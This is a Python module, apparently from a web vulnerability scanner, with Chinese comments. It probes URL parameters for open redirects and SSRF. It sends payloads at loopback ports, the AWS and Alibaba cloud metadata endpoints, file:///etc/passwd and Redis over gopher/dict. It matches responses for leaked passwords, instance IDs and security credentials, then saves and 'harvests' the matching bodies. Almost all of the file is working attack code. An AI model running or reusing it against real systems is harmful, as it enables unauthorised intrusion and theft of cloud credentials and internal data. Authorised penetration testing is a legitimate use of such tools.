"""URL 类：开放重定向（Open Redirect）+ SSRF。

重定向判定看未跟随跳转的 Location，或跟随后的最终 URL；
SSRF 判定看回显里的内网特征（/etc/passwd、云元数据、redis、SSH banner）。
"""
from __future__ import annotations

import re
import urllib.parse

from .util import Budget, hit, say, step, trim, warn
from .web import Session, strip_param

REDIR_PARAMS = ["url", "redirect", "next", "return", "returnurl", "back", "jump", "target",
                "site", "domain", "callback", "link", "u", "r", "goto", "dest", "continue",
                "to", "out", "forward", "img", "image", "file", "api", "proxy", "fetch", "src"]
EVIL = "example.com"

REDIR_PAYLOADS = [
    f"//{EVIL}", f"https://{EVIL}", f"http://{EVIL}", f"/\\{EVIL}",
    f"\\\\{EVIL}", f"//{EVIL}/%2f..", f"https:{EVIL}", f"////{EVIL}",
    f"http://target@{EVIL}", f"//{EVIL}?x=1", f"//{EVIL}/\\\\target",
]

SSRF_PAYLOADS = [
    ("内网 80", "http://127.0.0.1:80/"),
    ("内网 8080", "http://127.0.0.1:8080/"),
    ("内网 22", "http://127.0.0.1:22/"),
    ("IPv6 环回", "http://[::1]:80/"),
    ("云元数据", "http://169.254.169.254/latest/meta-data/"),
    ("阿里云元数据", "http://100.100.100.200/latest/meta-data/"),
    ("file 协议", "file:///etc/passwd"),
    ("dict 协议", "dict://127.0.0.1:6379/info"),
    ("gopher 协议", "gopher://127.0.0.1:6379/_INFO"),
]

SSRF_EVIDENCE = re.compile(
    r"(root:x:0:0|meta-data|redis_version|SSH-2\.0|uid=\d+|\[extensions\]|"
    r"HTTP/1\.[01] \d{3}|instance-id|security-credentials)", re.I
)


class UrlNav:
    def __init__(self, url: str, param: str = "", budget: float = 60,
                 out=None, sess: Session | None = None):
        self.url = url
        self.param = param
        self.sess = sess or Session()
        self.nofollow = Session(follow=False)
        self.budget = Budget(budget)
        self.out = out

    def _send(self, param: str, value: str, follow: bool) -> tuple[str, str, int]:
        s = self.sess if follow else self.nofollow
        r = s.get(strip_param(self.url, param), params={param: value}, timeout=10)
        loc = r.header("location")
        final = r.url
        return r.text, (loc or final), r.status

    # ---------- 开放重定向 ----------
    def redirect(self, params: list[str] | None = None) -> list[dict]:
        step(f"开放重定向 {self.url}")
        cands = [self.param] if self.param else ([p for p in params if p and p.lower() in REDIR_PARAMS]
                                                or [p for p in REDIR_PARAMS if re.search(rf"[?&]{p}=", self.url)])
        if not cands:
            cands = params or REDIR_PARAMS[:8]
        found = []
        for p in cands[:6]:
            for pl in REDIR_PAYLOADS:
                if self.budget.over(2):
                    return found
                body, loc, status = self._send(p, pl, follow=False)
                ok_loc = EVIL in (loc or "") and "target" not in (loc or "").split(EVIL)[0][-12:]
                if status in (301, 302, 303, 307, 308) and ok_loc:
                    found.append({"param": p, "payload": pl, "status": status, "location": loc})
                    hit(f"重定向命中 {p}={pl} -> {trim(loc, 70)}")
                    break
                body2, loc2, _ = self._send(p, pl, follow=True)
                # 跟随后的 URL 里带着 payload 不算重定向 —— 必须真的换了主机
                same_host = re.match(r"https?://([^/?#]+)", loc2 or "")
                if same_host and same_host.group(1) == re.match(r"https?://([^/?#]+)", self.url).group(1):
                    continue
                if EVIL in loc2 and "http" in loc2:
                    found.append({"param": p, "payload": pl, "status": "follow", "location": loc2})
                    hit(f"重定向命中(跟随) {p}={pl} -> {trim(loc2, 70)}")
                    break
        if not found:
            say("  未发现开放重定向")
        return found

    # ---------- SSRF ----------
    def ssrf(self, params: list[str] | None = None) -> list[dict]:
        step(f"SSRF {self.url}")
        cands = [self.param] if self.param else [p for p in (params or []) if p]
        if not cands:
            cands = [p for p in REDIR_PARAMS if re.search(rf"[?&]{p}=", self.url)] or REDIR_PARAMS[:6]
        found = []
        for p in cands[:6]:
            base_body, _, _ = self._send(p, "http://127.0.0.1:1/", follow=True)
            for label, pl in SSRF_PAYLOADS:
                if self.budget.over(2):
                    return found
                body, loc, status = self._send(p, pl, follow=True)
                m = SSRF_EVIDENCE.search(body or "")
                if m:
                    found.append({"param": p, "label": label, "payload": pl,
                                  "evidence": m.group(0), "status": status})
                    hit(f"SSRF 命中 [{label}] {p}={trim(pl, 50)}  ->  {m.group(0)}")
                    if self.out:
                        self.out.save(f"ssrf_{p}_{label.replace(' ', '_')}.txt", body[:20000])
                        self.out.harvest(body)
                    break
                if status and status >= 200 and body and abs(len(body) - len(base_body)) > 80 \
                        and not re.search(r"(error|invalid|not allowed|denied|失败|错误)", body, re.I):
                    say(f"  ~ {label} 响应异常（{status}, {len(body)}B，基线 {len(base_body)}B），需人工确认")
        if not found:
            say("  未发现回显型 SSRF（盲 SSRF 需带外平台）")
        return found
